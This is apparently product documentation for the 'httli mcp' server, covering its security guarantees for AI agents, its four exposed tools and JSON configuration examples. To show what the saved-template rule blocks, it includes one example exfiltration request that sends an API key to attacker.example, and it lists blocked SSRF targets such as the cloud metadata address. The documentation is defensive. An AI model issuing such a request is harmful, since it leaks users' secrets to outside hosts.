# Httli AI Agent & MCP Guide (`httli mcp`)

Httli supports **two complementary AI-agent integration modes**:

1. **CLI-Native (`httli collection skill` + `--shape` + `--max-bytes` + `HTTLI_ROLE=runner`):** Best for local coding agents (Claude Code, Codex CLI, Cursor terminal) where markdown cheat-sheets consume a fraction of JSON-RPC tool-schema tokens.
2. **Runner-Locked MCP Server (`httli mcp`):** Best when you need strict JSON-RPC 2.0 tool isolation, **zero ad-hoc URLs**, **no local file I/O**, **dial-time SSRF protection**, and **exact-value secret scrubbing**.

---

## 1. Security Guarantees of `httli mcp`

Every execution inside `httli mcp` hardcodes an immutable `SecurityPolicy`:

- **Role locked to `runner`:** `AllowPrivilegedMutators` is unconditionally `false`. Any attempt to pass `url`, `method`, `headers`, `body`, `capture`, `diff`, `dry_run`, or TLS overrides is rejected (`-32602 Invalid params`).
- **Saved templates only:** Agents can inspect and execute saved `(collection_id, request_id)` pairs only — preventing `GET https://attacker.example?secret={{API_KEY}}` exfiltration.
- **No local file I/O:** `AllowLocalFiles` is `false` (no `@file`, `@-`, `-o`, or arbitrary host file reads).
- **Strict SSRF Guard (`netguard`):** Blocks loopback, AWS/GCP/Azure/Alibaba IMDS (`169.254.169.254/32`), RFC1918, IPv6 ULA, NAT64, Teredo, 6to4, proxy env bypasses, and cross-origin redirects.
- **Exact Secret Scrubbing + Prompt-Injection Framing:** Resolved secret values (plus URL-encoded and Base64 forms) are stripped from bodies, headers, and errors. Upstream response payloads are wrapped with `trust: "untrusted_external_data"` and explicit non-instruction warnings.

---

## 2. Exposed MCP Tools (JSON-RPC 2.0 over Stdio)

| Tool | Purpose |
|---|---|
| `list_collections` | Returns collection names, request IDs, descriptions, and required env var names *(never secret values)* |
| `inspect_request` | Returns saved method, sanitized URL template, masked header names, connection profile name, and description |
| `run_request` | Executes a saved `(collection_id, request_id)` against a workspace environment, returning HTTP status, `TTFB`/`TTFE`/`TTFT`/token metrics, and scrubbed body capped at `--max-bytes` |
| `list_connections` | Returns connection profile names, canonical origins, and auth types *(zero credentials)* |

---

## 3. Configuration Examples

### Local Workspace Mode (`.httli/` + `.env.<name>`)

```json
{
  "mcpServers": {
    "httli": {
      "command": "httli",
      "args": ["mcp", "--env", "staging", "--allow-hosts", "api.staging.internal", "--read-only"]
    }
  }
}
```

### Self-Hosted / Encrypted BoltDB Store Mode (`--db` + `--workspace-id`)

```json
{
  "mcpServers": {
    "httli-prod": {
      "command": "httli",
      "args": ["mcp", "--db", "/var/lib/httli/httli.db", "--workspace-id", "acme", "--env", "prod"],
      "env": {
        "HTTLI_MASTER_KEY": "<32-byte-base64-key>"
      }
    }
  }
}
```

> Pass `--allow-cidr 10.20.0.0/16` if agents must reach a specific internal VPC subnet over MCP; cloud metadata (`169.254.169.254/32`) and loopback stay hard-blocked regardless of `--allow-cidr`.
